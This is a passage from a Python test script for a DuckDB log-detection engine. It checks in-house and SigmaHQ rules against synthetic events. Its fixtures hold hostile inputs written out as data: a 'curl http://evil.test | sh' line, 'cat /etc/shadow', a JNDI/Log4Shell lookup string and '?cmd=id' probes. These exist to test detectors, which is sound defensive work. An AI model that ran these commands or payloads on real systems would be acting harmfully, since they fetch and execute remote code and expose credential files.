    r4005_az_write = add_row(ts=t0, srcip="203.0.113.54", username="azadmin", extras=json.dumps({"operationName.value": "Microsoft.Insights/diagnosticSettings/write"}))
    r4005_az_fail = add_row(ts=t0, srcip="203.0.113.54", username="azadmin", extras=json.dumps({"operationName.value": "Microsoft.Insights/activityLogAlerts/delete", "status.value": "Failed"}))
    r4005_gcp = add_row(ts=t0, srcip="203.0.113.55", username="gcpadmin", extras=json.dumps({"protoPayload.methodName": "google.iam.admin.v1.SetIamPolicy"}))
    r4005_gcp_fail = add_row(ts=t0, srcip="203.0.113.55", username="gcpadmin", extras=json.dumps({"protoPayload.methodName": "google.iam.admin.v1.SetIamPolicy", "protoPayload.status.code": "7"}))
    r4005_malformed = add_row(ts=t0, srcip="203.0.113.56", username="badjson", extras="{truncated-not-json")
    r4005_benign = add_row(ts=t0, srcip="203.0.113.53", username="ci", extras=json.dumps({"eventName": "DescribeInstances"}))

    # Run in-house rules (non-Sigma) for deterministic assertion of Waves 2-3
    inhouse_only = [(rid, sql) for rid, sql in rules.RULES if not rid.startswith("SIGMA-")]
    rules.apply_rules(con, rules=inhouse_only)

    def hits_by(rid: str, col: str = "srcip") -> set:
        return {r[0] for r in con.execute(
            f"SELECT DISTINCT r.{col} FROM findings f JOIN raw_events r USING (row_id) WHERE f.rid = ?", [rid]
        ).fetchall()}

    def hit_rows(rid: str) -> set[int]:
        return {r[0] for r in con.execute("SELECT row_id FROM findings WHERE rid = ?", [rid]).fetchall()}

    check(hits_by("R2000") == {"198.51.100.2", "198.51.100.99", "198.51.100.98", "198.51.100.97", "198.51.100.96", "198.51.100.95"},
          f"R2000 1h window ignores 30d spread ({hits_by('R2000')})")
    r2008_rows = hit_rows("R2008")
    check(hits_by("R2008") == {"198.51.100.2", "198.51.100.98", "198.51.100.97"}
          and {r2008_interleaved, r2008_samesec_hit} <= r2008_rows
          and not ({r2008_early_login, r2008_samesec_fp, r2008_diffuser_fp} & r2008_rows),
          f"R2008 catches interleaved + same-second logins, skips pre-burst & early/diff-user same-second ({hits_by('R2008')})")
    check(hits_by("R2002") == {"198.51.100.4"}, f"R2002 1h window ignores 10d spread ({hits_by('R2002')})")
    check("203.0.113.30" not in hits_by("R2003"),
          f"R2003 does not double-fire on HTTP path 404 scan ({hits_by('R2003')})")
    check(hits_by("R2005", "username") == {"km23user"}, f"R2005 7d window preserves multi-day Entra KM23 ({hits_by('R2005', 'username')})")
    check(hits_by("R2006", "username") == {"pooluser"}, f"R2006 sliding 1h window catches clock-hour straddle ({hits_by('R2006', 'username')})")
    check(hits_by("R2009") == {"198.51.100.41"}, f"R2009 24h window ignores 30d spread ({hits_by('R2009')})")
    check(hits_by("R3001") == {"10.0.1.5"}, f"R3001 cumulative 1h catches chunked 6x10MB exfil ({hits_by('R3001')})")

    r4001_hits = hit_rows("R4001")
    check({r4001_sqli, r4001_cmd, r4001_redir, r4001_trav, r4001_ecs403, r4001_allow404, r4001_env} <= r4001_hits
          and not ({r4001_ok, r4001_paypal, r4001_owa} & r4001_hits),
          f"R4001 catches SQLi/shell-cmd/traversal/.env and skips benign PayPal/OWA ?cmd= ({r4001_hits})")
    lvl_sqli, lvl_redir, lvl_trav, lvl_ecs403, lvl_allow404 = (
        con.execute("SELECT lvl FROM findings WHERE rid = 'R4001' AND row_id = ?", [r4001_sqli]).fetchone()[0],
        con.execute("SELECT lvl FROM findings WHERE rid = 'R4001' AND row_id = ?", [r4001_redir]).fetchone()[0],
        con.execute("SELECT lvl FROM findings WHERE rid = 'R4001' AND row_id = ?", [r4001_trav]).fetchone()[0],
        con.execute("SELECT lvl FROM findings WHERE rid = 'R4001' AND row_id = ?", [r4001_ecs403]).fetchone()[0],
        con.execute("SELECT lvl FROM findings WHERE rid = 'R4001' AND row_id = ?", [r4001_allow404]).fetchone()[0],
    )
    check(lvl_sqli == 8 and lvl_redir == 4 and lvl_trav == 4 and lvl_ecs403 == 4 and lvl_allow404 == 8,
          f"R4001 severity: 200/allow-404 stay high (8), 3xx/deny/null-403 capped medium (4): {(lvl_sqli, lvl_redir, lvl_trav, lvl_ecs403, lvl_allow404)}")
    check(hit_rows("R4002") == {r4002_hit}
          and not ({r4002_causal_fp, r4002_samesec_fp, r4002_favicon, r4002_otherpath} & hit_rows("R4002")),
          f"R4002 catches same-path 4x401->200 only and skips cross-path/favicon/causal-inversion FP ({hit_rows('R4002')})")
    r4003_hits = hit_rows("R4003")
    r4003_lvl = con.execute("SELECT DISTINCT lvl FROM findings WHERE rid = 'R4003'").fetchall()
    check(len(r4003_hits) == 22 and r4003_ok200 not in r4003_hits and hits_by("R4003") == {"203.0.113.30"}
          and r4003_lvl == [(2,)],
          f"R4003 flags 22 404 rows at low (2), skips 200 and 22d slow ({len(r4003_hits)}, {r4003_lvl})")
    r4004_hits = hit_rows("R4004")
    r4004_descrs = [r[0] for r in con.execute("SELECT descr FROM findings WHERE rid = 'R4004'").fetchall()]
    lvl_long = con.execute("SELECT lvl FROM findings WHERE rid = 'R4004' AND row_id = ?", [r4004_long]).fetchone()[0]
    lvl_multi = con.execute("SELECT lvl FROM findings WHERE rid = 'R4004' AND row_id = ?", [min(r4004_multi_rows)]).fetchone()[0]
    check(len(r4004_hits) == 65 and r4004_long in r4004_hits and r4004_multi_rows <= r4004_hits
          and lvl_multi == 8 and lvl_long == 4
          and not (({r4004_cdn, r4004_av, r4004_saas, r4004_arpa, r4004_dkim, r4004_2lbl, r4004_internal} | r4004_coth_rows) & r4004_hits)
          and all("DNS DNS" not in d for d in r4004_descrs),
          f"R4004 flags single+multi-label tunneling (high=8) + isolated long label (medium=4), skips CDN/AV/SaaS/internal/.co.th/.co.id ({len(r4004_hits)})")
    r4005_hits = hit_rows("R4005")
    expected_r4005 = {
        r4005_stop, r4005_key, r4005_gd, r4005_okta, r4005_okta_fail,
        r4005_deny, r4005_err, r4005_az, r4005_az_write, r4005_az_fail,
        r4005_gcp, r4005_gcp_fail,
    }
    check(r4005_hits == expected_r4005
          and not ({r4005_benign, r4005_malformed} & r4005_hits),
          f"R4005 survives malformed extras and catches AWS/Okta/Azure/GCP ops ({len(r4005_hits)})")
    # I3: RULE_APPLIES['R4005'] fires on dot-qualified GCP op in action when extras IS NULL
    con_gcp_noex = duckdb.connect()
    con_gcp_noex.execute(db.SCHEMA)
    intel.create_table(con_gcp_noex)
    con_gcp_noex.execute(
        "INSERT INTO raw_events (row_id, ts, srcip, username, action) VALUES "
        "(0, TIMESTAMP '2026-07-01 10:00:00', '203.0.113.60', 'gcpbot', 'google.iam.admin.v1.SetIamPolicy')"
    )
    gcp_m = rules.apply_rules(con_gcp_noex, rules=[(r, s) for r, s in rules.RULES if r == "R4005"])
    check(gcp_m.get("R4005") == 1, f"R4005 RULE_APPLIES fires on dot-qualified action with extras IS NULL ({gcp_m})")
    def _r4005_meta(rid_row):
        return con.execute("SELECT mitre, lvl FROM findings WHERE rid = 'R4005' AND row_id = ?", [rid_row]).fetchone()
    check(_r4005_meta(r4005_stop) == (["T1562.008"], 8)
          and _r4005_meta(r4005_gd) == (["T1562.008"], 8)
          and _r4005_meta(r4005_key) == (["T1098"], 8)
          and _r4005_meta(r4005_az) == (["T1562.008"], 8)
          and _r4005_meta(r4005_gcp) == (["T1098"], 8)
          and _r4005_meta(r4005_deny) == (["T1562.008"], 4)
          and _r4005_meta(r4005_err) == (["T1562.008"], 4)
          and _r4005_meta(r4005_az_write) == (["T1562.008"], 4)
          and _r4005_meta(r4005_az_fail) == (["T1562.008"], 4)
          and _r4005_meta(r4005_gcp_fail) == (["T1098"], 4)
          and _r4005_meta(r4005_okta_fail) == (["T1098"], 4),
          "R4005 MITRE tags & AWS/Azure/GCP/Okta denied + dual-use medium caps correct")
    entra_mat = _products.matrix(["entra", "exchange"], rules.RULE_PRODUCT, rules.RULE_SUPERSEDED)
    entra_rids = {rid for cell in entra_mat[0]["areas"] for rid in cell["rules"]}
    exch_rids = {rid for cell in entra_mat[1]["areas"] for rid in cell["rules"]}
    check("R4005" not in entra_rids and not ({"R3007", "R3008", "R3009", "R4001", "R4002", "R4003", "R4004", "R4005"} & exch_rids),
          f"products.matrix(['entra', 'exchange']) does not advertise extended v2 rules")

    # Metadata, Thai labels, areas check
    new_rids = ("R3007", "R3008", "R3009", "R4001", "R4002", "R4003", "R4004", "R4005")
    check(not rule_meta.problems(), f"rule_meta.problems() empty ({rule_meta.problems()})")
    check(all(r in areas.AREA_OF and r in rules.RULE_LEVEL and r in rules.RULE_LABELS and r in report_th.RULE for r in new_rids),
          "all 8 new rules present in areas, RULE_LEVEL, RULE_LABELS, and report_th.RULE")

    # ------------------------------------------------------------------ Wave 4
    print("Wave 4: non-Windows SigmaHQ engine")
    # 4a. Unit test sigma_generic SQL generation + group scoping + zero built-in bleed
    syn_rule = {
        "id": "11111111-2222-3333-4444-555555555555",
        "rid": "SIGMA-11111111-2222-3333-4444-555555555555",
        "title": "Test CloudTrail StopLogging",
        "author": "TestAuthor",
        "status": "test",
        "level": "high",
        "folder": "rules",
        "group": "aws_cloudtrail",
        "logsource": {"product": "aws", "service": "cloudtrail"},
        "techniques": ["T1562.008"],
        "tactics": ["defense-evasion"],
        "fields": ["eventName", "eventSource"],
        "conditions": ['"eventSource" ILIKE \'%cloudtrail.amazonaws.com%\' AND "eventName" ILIKE \'StopLogging\''],
    }
    con_sg = duckdb.connect()
    con_sg.execute(db.SCHEMA)
    intel.create_table(con_sg)
    con_sg.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
    con_sg.execute(
        "INSERT INTO raw_events (row_id, ts, srcip, username, extras) VALUES "
        "(0, TIMESTAMP '2026-07-01 10:00:00', '203.0.113.50', 'eve', ?)",
        [json.dumps({"eventName": "StopLogging", "eventSource": "cloudtrail.amazonaws.com"})],
    )
    # Built-in paloalto row with same JSON should be ignored by GROUP_WHERE (product IS NULL)
    con_sg.execute(
        "INSERT INTO raw_events (row_id, ts, srcip, product, extras) VALUES "
        "(1, TIMESTAMP '2026-07-01 10:00:00', '203.0.113.50', 'paloalto', ?)",
        [json.dumps({"eventName": "StopLogging", "eventSource": "cloudtrail.amazonaws.com"})],
    )
    con_sg.execute(sigma_generic.finding_sql(syn_rule))
    sg_hits = con_sg.execute("SELECT row_id, descr, entity_src, entity_user FROM findings").fetchall()
    check(len(sg_hits) == 1 and sg_hits[0][0] == 0 and "TestAuthor" in sg_hits[0][1]
          and sg_hits[0][2] == "203.0.113.50" and sg_hits[0][3] == "eve",
          f"sigma_generic matches CloudTrail row, attributes DRL 1.1 author, skips built-in product ({sg_hits})")

    # 4a-extra. cs-uri-query / cs-uri-stem / c-uri-extension + GROUP_WHERE['linux'] Windows backslash exclusion + malformed JSON resilience
    con_q = duckdb.connect()
    con_q.execute(db.SCHEMA)
    con_q.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
    con_q.execute(
        "INSERT INTO raw_events (row_id, url) VALUES "
        "(0, '/admin/eval'), "
        "(1, '/redirect?next=https://x.test/a?cmd=id'), "
        "(2, 'https://example.sh'), "
        "(3, 'https://evil.org/wp-login.php?x=1')"
    )
    q_res = con_q.execute(
        f"SELECT row_id, {sigma_generic._HTTP_COMMON['cs-uri-stem']}, "
        f"{sigma_generic._HTTP_COMMON['cs-uri-query']}, "
        f"{sigma_generic._HTTP_COMMON['c-uri-extension']} FROM raw_events r ORDER BY row_id"
    ).fetchall()
    check(q_res == [
        (0, "/admin/eval", None, None),
        (1, "/redirect", "next=https://x.test/a?cmd=id", None),
        (2, "", None, None),
        (3, "/wp-login.php", "x=1", "php"),
    ], f"cs-uri-stem/query/extension handle full URLs, pathless TLD, query-less, and 2nd '?' ({q_res})")
    con_otrf = duckdb.connect()
    con_otrf.execute(db.SCHEMA)
    con_otrf.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
    con_otrf.execute(
        "INSERT INTO raw_events (row_id, program, extras) VALUES "
        "(0, NULL, ?), (1, NULL, ?), (2, 'C:\\Windows\\System32\\cmd.exe', ?), "
        "(3, NULL, ?), (4, '/usr/bin/vim', ?), (5, NULL, ?)",
        [
            json.dumps({"Channel": "Microsoft-Windows-Sysmon/Operational", "EventID": "1",
                        "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c whoami"}),
            json.dumps({"Image": "C:\\Windows\\System32\\powershell.exe", "CommandLine": "powershell -enc AAA"}),
            json.dumps({"process.command_line": "cmd.exe /c dir"}),
            "{malformed-json-row",
            json.dumps({"file.path": "/etc/passwd"}),
            json.dumps({"process.executable": "/usr/bin/curl", "process.command_line": "curl http://evil.test | sh"}),
        ],
    )
    lnx_ok = sigma_generic.prepare_group(con_otrf, "linux", {})
    lnx_rows = [r[0] for r in con_otrf.execute(f"SELECT row_id FROM {sigma_generic.group_table('linux')} ORDER BY row_id").fetchall()] if lnx_ok else []
    check(lnx_ok and lnx_rows == [4, 5],
          f"GROUP_WHERE['linux'] excludes Windows paths (incl. r.program), survives malformed JSON, and matches ECS Linux ({lnx_rows})")
    # Proxy vs Webserver separation: plain inbound '/index.php' without domain does NOT enter proxy group
    con_prx = duckdb.connect()
    con_prx.execute(db.SCHEMA)
    con_prx.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
    con_prx.execute(
        "INSERT INTO raw_events (row_id, url, http_method, http_status) VALUES "
        "(0, '/index.php', 'GET', 200), (1, 'https://evil.org/stage2.bin', 'GET', 200)"
    )
    prx_rows = [r[0] for r in con_prx.execute(f"SELECT row_id FROM raw_events r WHERE {sigma_generic.GROUP_WHERE['proxy']}").fetchall()]
    check(prx_rows == [1], f"GROUP_WHERE['proxy'] skips plain inbound '/index.php' and matches full URL ({prx_rows})")

    # 4b. Full bundle test when /opt/sigma/generic_rules.json is present (Docker image)
    gb = sigma_generic.bundle()
    if gb["rules"]:
        win_rids = {r["rid"] for r in sigma.bundle()["rules"]}
        gen_sugg = [r for r in gb["rules"] if sigma_generic.suggests(r)]
        gen_marks = [r for r in gb["rules"] if sigma_generic.runnable(r) and not sigma_generic.suggests(r)]
        overlap = win_rids & {r["rid"] for r in rules_sigma_generic._SUGGEST}
        check(not overlap, f"zero UUID overlap between Windows and non-Windows SigmaHQ ({len(overlap)})")
        check(len(gen_sugg) >= 200, f"bundled non-Windows SigmaHQ suggesting rules >= 200 ({len(gen_sugg)})")

        # SQL dry-run of 100% runnable non-Windows SigmaHQ rules on DuckDB (using prepared group tables)
        con_dry = duckdb.connect()
        con_dry.execute(db.SCHEMA)
        intel.create_table(con_dry)
        con_dry.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
        for g in sigma_generic.GROUP_WHERE:
            con_dry.execute(
                f"CREATE OR REPLACE TEMP TABLE {sigma_generic.group_table(g)} AS "
                "SELECT row_id, srcip, dstip, dstport, username, program, hostname, action, verdict, app, "
                "bytes_sent, bytes_recv, category, domain, url, http_method, http_status, user_agent, "
                "try_cast(extras AS JSON) AS extras FROM raw_events WHERE FALSE"
            )
        errs = {}
        for rid, sql in rules_sigma_generic.RULES:
            try:
                con_dry.execute(sql)
            except Exception as exc:
                errs[rid] = str(exc)[:160]
        check(not errs, f"100% non-Windows SigmaHQ finding SQL dry-run OK ({len(rules_sigma_generic.RULES)} rules, {len(errs)} err)")
        m_errs = {}
        for r in gen_marks:
            try:
                con_dry.execute(
                    f"WITH {sigma_generic.logs_cte(r, prepared=True)} SELECT row_id FROM logs WHERE {sigma_generic.condition(r)} LIMIT 1"
                )
            except Exception as exc:
                m_errs[r["rid"]] = str(exc)[:160]
        check(not m_errs, f"100% non-Windows SigmaHQ mark SQL dry-run OK ({len(gen_marks)} rules, {len(m_errs)} err)")

        # Live hit test against real bundled SigmaHQ rules: CloudTrail + Webserver + Linux
        con_live = duckdb.connect()
        con_live.execute(db.SCHEMA)
        intel.create_table(con_live)
        con_live.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
        con_live.execute(
            "INSERT INTO raw_events (row_id, ts, srcip, username, extras) VALUES "
            "(0, TIMESTAMP '2026-07-01 10:00:00', '203.0.113.88', 'root', ?)",
            [json.dumps({
                "eventSource": "cloudtrail.amazonaws.com",
                "eventName": "StopLogging",
                "userIdentity.type": "Root",
                "awsRegion": "us-east-1",
            })],
        )
        con_live.execute(
            "INSERT INTO raw_events (row_id, ts, srcip, url, http_method, http_status, user_agent) VALUES "
            "(1, TIMESTAMP '2026-07-01 10:01:00', '203.0.113.89', '/index.php?cmd=id', 'GET', 200, "
            "'${jndi:ldap://evil.test/a}')"
        )
        con_live.execute(
            "INSERT INTO raw_events (row_id, ts, hostname, username, program, extras) VALUES "
            "(2, TIMESTAMP '2026-07-01 10:02:00', 'web01', 'root', '/usr/bin/cat', ?)",
            [json.dumps({
                "Image": "/usr/bin/cat",
                "CommandLine": "cat /etc/shadow",
            })],
        )
        failures = {}
        matched = rules.apply_rules(con_live, rules=rules_sigma_generic.RULES, failures=failures)
        mark_rec = sigma_generic.apply_marks(con_live)
        marks_before = con_live.execute("SELECT count(*) FROM sigma_marks").fetchone()[0]
        sigma_generic.apply_marks(con_live)
        marks_after = con_live.execute("SELECT count(*) FROM sigma_marks").fetchone()[0]
        check(not failures and not mark_rec.get("errors") and marks_before == marks_after,
              f"real non-Windows SigmaHQ findings + idempotent marks ran with 0 SQL errors ({failures}, {mark_rec.get('errors')}, marks={marks_after})")
        matched_rows = {r[0] for r in con_live.execute("SELECT DISTINCT row_id FROM findings").fetchall()}
        marked_rows = {r[0] for r in con_live.execute("SELECT DISTINCT row_id FROM sigma_marks").fetchall()}
        any_rows = matched_rows | marked_rows
        check(1 in matched_rows and (0 in any_rows),
              f"real bundled SigmaHQ matched Webserver finding (row 1) & CloudTrail (row 0): findings={sorted(matched_rows)}, marks={sorted(marked_rows)}, rules={len(matched)}")

        # Built-in Windows/PaloAlto/sshd rows must trigger 0 non-Windows SigmaHQ rules
        con_bi = duckdb.connect()
        con_bi.execute(db.SCHEMA)
        intel.create_table(con_bi)
        con_bi.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
        con_bi.execute(
            "INSERT INTO raw_events (row_id, ts, srcip, product, raw) VALUES "
            "(0, TIMESTAMP '2026-07-01 10:00:00', '10.0.0.1', 'paloalto', 'x'), "
            "(1, TIMESTAMP '2026-07-01 10:00:00', '10.0.0.2', 'linux', 'Failed password for root')"
        )
        bi_matched = rules.apply_rules(con_bi, rules=rules_sigma_generic.RULES)
        check(not bi_matched, f"built-in PaloAlto/sshd rows trigger 0 non-Windows SigmaHQ rules ({bi_matched})")
    else:
        check(True, "host run without /opt/sigma/generic_rules.json skips live bundle check cleanly")

    print("\nUNIVERSAL DETECTION V2 OK" if not FAILED else f"\n{len(FAILED)} FAILED")
    return 1 if FAILED else 0


if __name__ == "__main__":
    sys.exit(main())
